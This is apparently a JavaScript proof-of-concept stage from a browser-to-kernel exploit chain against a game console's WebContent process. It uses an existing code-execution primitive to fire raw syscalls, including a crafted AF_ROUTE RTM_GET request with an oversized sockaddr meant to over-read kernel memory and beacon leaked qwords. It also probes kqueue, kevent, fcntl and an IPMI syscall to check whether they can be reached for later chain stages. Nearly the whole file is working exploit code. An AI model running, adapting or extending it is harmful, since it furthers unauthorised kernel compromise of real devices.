// p901 -- Session 1 anchor probe (bench hex0x42424242, 2026-12-14).
//
// ONE boot, three measurements, ordered so every risky call is LAST in its round and
// every summary is beaconed before the next risky call fires (a kill can only cost
// what comes after it):
//
//   (a) AF_ROUTE RTM_GET RTA_AUTHOR reply capture. Round 0 is the exact 2026-12-09
//       sequence from galb_run2.log pid 217: socket -> setsockopt -> write -> nanosleep
//       -> recvfrom -> close, fd literal 5 (deterministic in the chain flow, 6/6 device
//       precedent; a retry round covers fd != 5). Request = the 496 SHA-256-verified
//       bytes posted on issue #357 (rtm_msglen 0x1f0, addrs 0x41, DST sa_len 0x58
//       127.0.0.1, AUTHOR sa_len 0xff AF_INET6). The reply over-read (recv 0x1c8) is
//       dumped via PROBE_OUTPUTS windows identical to the Dec 9 run AND summarized in
//       a ROUTE_SUM beacon (canonical qwords at +0x108/+0x110/+0x138/+0x148/+0x170/
//       +0x178/+0x188) so the pairing with the fault-code oracle base (Lua pods
//       1001a/1002a, same cold boot) does not depend on offline re-parsing.
//
//   (b) kqueue(362) open + kevent(363) zero-change drain + fcntl(92) F_GETFL/F_GETFD
//       on the fd this run itself opened. The old 260a F_GETFD oracle never showed
//       the fds it probed as open, so the "F_GETFD returns -1 on open fds" claim is
//       unproven; KQ_SUM/KQ2_SUM settle it. kevent(363) has NEVER been measured from
//       WebContent (the 12-10 payload misrouted to 560 = debug_init).
//
//   (c) sys622 ipmimgr status query (cmd 0x100, the p900 call -- one read-only
//       reachability datapoint from WebContent; gates the IPMI H5 chain family).
//       Safety shape from probes 241a (14.10 game process, returned 0 +
//       buf[0]=0x8002004E): size literal 0x40 in ARG5, arg3 = mapped writable buffer,
//       cmd 0x100 only (0x400..0x493 are NOT issued), never six zeros.
//
//   Bonus: kqueueex(141) return shape from WebContent (presence table shows a live
//       handler returning EINVAL=22 on garbage args from the game process; called
//       with (0,0,0,0) in the final round, after everything else is beaconed).
//
// ROUND MECHANICS (bench-ext boot.js): round 0's plan runs inside the pivot pass;
// rounds 1+ re-capture and re-trigger. A call's return is readable only in the NEXT
// round via POC_PREV ([0] = the harness getpid). The POC_RES loop starts at plan[1],
// so plan[0]'s result (the socket fd) is only visible in POC_PREV -- same as Dec 9.
// POC_ROUNDS = 7 covers the retry path; the clean path ends one round early via
// poc_done(). All state in globalThis.S1 (no top-level const/let: same-page re-fetch
// collides otherwise). Setsockopt is SO_RCVTIMEO {1s,0} so a missing reply cannot
// hang the pivot round forever.
var REQ_HEX = 'f0010504000000000000000041000000000000003412000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000005802aaaa7f000001aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaff1caaaaaaaaaaaa00000000adde000001000000adde000002000000adde000003000000adde000004000000adde000005000000adde000006000000adde000007000000adde000008000000adde000009000000adde00000a000000adde00000b000000adde00000c000000adde00000d000000adde0000aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa';

function s1_u64hex(S, off) {
  const base = native_context.stage.backing;
  const lo = stage_view.getUint32(S.rep - base + off, true);
  const hi = stage_view.getUint32(S.rep - base + off + 4, true);
  return ((BigInt(hi) << 32n) | BigInt(lo)).toString(16).padStart(16, '0');
}

function s1_route_sum(S) {
  const base = native_context.stage.backing;
  const mlen = stage_view.getUint32(S.rep - base, true) & 0xffff;
  beacon('ROUTE_SUM', 'mlen=0x' + mlen.toString(16) +
    '|r108=0x' + s1_u64hex(S, 0x108) +
    '|r110=0x' + s1_u64hex(S, 0x110) +
    '|r138=0x' + s1_u64hex(S, 0x138) +
    '|r148=0x' + s1_u64hex(S, 0x148) +
    '|r170=0x' + s1_u64hex(S, 0x170) +
    '|r178=0x' + s1_u64hex(S, 0x178) +
    '|r188=0x' + s1_u64hex(S, 0x188) + '|done=1');
  flush_beacons();
}

function s1_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 7;

  if (!globalThis.S1) {
    globalThis.S1 = {
      SOCKET: 0x61, SETSOCKOPT: 0x69, WRITE: 0x4, NANOSLEEP: 0xf0,
      RECVFROM: 0x1d, CLOSE: 6, KQUEUE: 0x16a, KEVENT: 0x16b,
      KQUEUEEX: 0x8d, FCNTL: 0x5c, SYS622: 622,
      phase: 'r0', retry: 0, kq_fd: 0, fin: undefined,
    };
    const S = globalThis.S1;
    S.req = malloc(0x200);
    S.rep = malloc(0x200);
    S.ibuf = malloc(0x200);
    S.tv = malloc(0x20);
    S.ts = malloc(0x20);
    S.ts2 = malloc(0x20);
    for (let i = 0; i < 496; i++) write8(S.req + i, parseInt(REQ_HEX.substr(i * 2, 2), 16));
    for (let i = 0; i < 0x200; i += 4) write32(S.ibuf + i, 0xdeadbeef);
    write64(S.tv, 1); write64(S.tv + 8, 0);    // timeval: 1 s rcv timeout
    write64(S.ts, 1); write64(S.ts + 8, 0);    // timespec: 1 s sleep
    globalThis.PROBE_OUTPUTS = [
      { addr: S.req + 0x98, length: 32, tag: 'req_098' },
      { addr: S.req + 0xf0, length: 48, tag: 'req_0f0' },
      { addr: S.rep + 0xc8, length: 64, tag: 'rep_0c8' },
      { addr: S.rep + 0x108, length: 64, tag: 'rep_108' },
      { addr: S.rep + 0x148, length: 64, tag: 'rep_148' },
      { addr: S.rep + 0x188, length: 64, tag: 'rep_188' },
    ];
  }
  const S = globalThis.S1;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 0 : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));

  const plan = [];
  const tags = [];
  const sc = (id, args, tag) => {
    tags.push(tag);
    plan.push({ rax: id, address: T.syscall_wrapper, args: args });
  };

  if (S.phase === 'r0') {
    S.phase = 'route';
    sc(S.SOCKET, [17, 3, 0], 'rt_sock');
    sc(S.SETSOCKOPT, [5, 0xffff, 0x1006, S.tv, 16], 'rt_sockopt');
    sc(S.WRITE, [5, S.req, 0x1f0], 'rt_write');
    sc(S.NANOSLEEP, [S.ts, S.ts2], 'rt_sleep');
    sc(S.RECVFROM, [5, S.rep, 0x1f0, 0, 0, 0], 'rt_recv');
    sc(S.CLOSE, [5], 'rt_close');
  } else if (S.phase === 'route') {
    const fd = s64(P[1]);
    if (fd > 0 && fd < 64 && fd !== 5) {
      S.retry = fd;
      S.phase = 'route2';
      sc(S.SETSOCKOPT, [fd, 0xffff, 0x1006, S.tv, 16], 'rt2_sockopt');
      sc(S.WRITE, [fd, S.req, 0x1f0], 'rt2_write');
      sc(S.NANOSLEEP, [S.ts, S.ts2], 'rt2_sleep');
      sc(S.RECVFROM, [fd, S.rep, 0x1f0, 0, 0, 0], 'rt2_recv');
      sc(S.CLOSE, [fd], 'rt2_close');
    } else {
      const wr = s64(P[3]);
      const rc = s64(P[5]);
      if (fd === 5 && rc > 0) {
        s1_route_sum(S);
      } else {
        beacon('ROUTE_ERR', 'fd=' + fd + '|sockopt=' + s64(P[2]) + '|write=' + wr + '|recv=' + rc + '|close=' + s64(P[6]) + '|done=1');
        flush_beacons();
      }
      sc(S.KQUEUE, [], 'kq_open');
      S.phase = 'kq';
    }
  } else if (S.phase === 'route2') {
    const rc = s64(P[4]);
    if (rc > 0) {
      s1_route_sum(S);
    } else {
      beacon('ROUTE_ERR2', 'fd=' + S.retry + '|sockopt=' + s64(P[1]) + '|write=' + s64(P[2]) + '|recv=' + rc + '|close=' + s64(P[5]) + '|done=1');
      flush_beacons();
    }
    sc(S.KQUEUE, [], 'kq_open');
    S.phase = 'kq';
  } else if (S.phase === 'kq') {
    S.kq_fd = s64(P[1]);
    beacon('KQ_SUM', 'kqfd=' + S.kq_fd + (S.retry ? '|retry_fd=' + S.retry : '') + '|done=1');
    flush_beacons();
    if (S.kq_fd > 0 && S.kq_fd < 64) {
      sc(S.KEVENT, [S.kq_fd, 0, 0, 0, 0, 0], 'kev_drain');
      sc(S.FCNTL, [S.kq_fd, 3, 0], 'fcntl_getfl');
      sc(S.FCNTL, [S.kq_fd, 1, 0], 'fcntl_getfd');
      S.phase = 'kev';
    } else {
      beacon('IPMI_CALL', 'sys=622|cmd=0x100|sub=0|size=0x40|extra=0|buf=0x' + S.ibuf.toString(16));
      flush_beacons();
      sc(S.SYS622, [0x100, 0, S.ibuf, 0, 0x40, 0], 'ipmi_status');
      S.phase = 'ipmi';
    }
  } else if (S.phase === 'kev') {
    beacon('KQ2_SUM', 'kqfd=' + S.kq_fd + '|kev_ret=' + s64(P[1]) + '|getfl=' + s64(P[2]) + '|getfd=' + s64(P[3]) + '|done=1');
    flush_beacons();
    beacon('IPMI_CALL', 'sys=622|cmd=0x100|sub=0|size=0x40|extra=0|buf=0x' + S.ibuf.toString(16));
    flush_beacons();
    sc(S.SYS622, [0x100, 0, S.ibuf, 0, 0x40, 0], 'ipmi_status');
    S.phase = 'ipmi';
  } else if (S.phase === 'ipmi') {
    const raw = (typeof P[1] === 'bigint') ? P[1] : null;
    const base = native_context.stage.backing;
    const iu32 = off => stage_view.getUint32(S.ibuf - base + off, true);
    let hex = '';
    for (let o = 0; o < 0x10; o += 4) hex += iu32(o).toString(16).padStart(8, '0') + (o < 0xc ? ',' : '');
    beacon('IPMI_SUM', 'ret=' + (raw === null ? 'na' : '0x' + raw.toString(16)) +
      '|buf0_10=' + hex + '|touched=' + (iu32(0) !== 0xdeadbeef ? 1 : 0) + '|done=1');
    flush_beacons();
    sc(S.KQUEUEEX, [0, 0, 0, 0], 'kqx');
    S.phase = 'kqx';
  } else if (S.phase === 'kqx') {
    beacon('KQX_SUM', 'ret=' + s64(P[1]) + '|done=1');
    flush_beacons();
    S.fin = r;
    plan.push({ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] });
    tags.push('fin');
  }

  globalThis.POC_TAGS = tags;
  if (plan.length === 0) plan.push({ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] });
  return plan;
}

function s1_done() {
  const S = globalThis.S1;
  return !!(S && S.fin !== undefined && (globalThis.POC_ROUND || 0) >= S.fin);
}

var poc_run = s1_run;
var poc_done = s1_done;
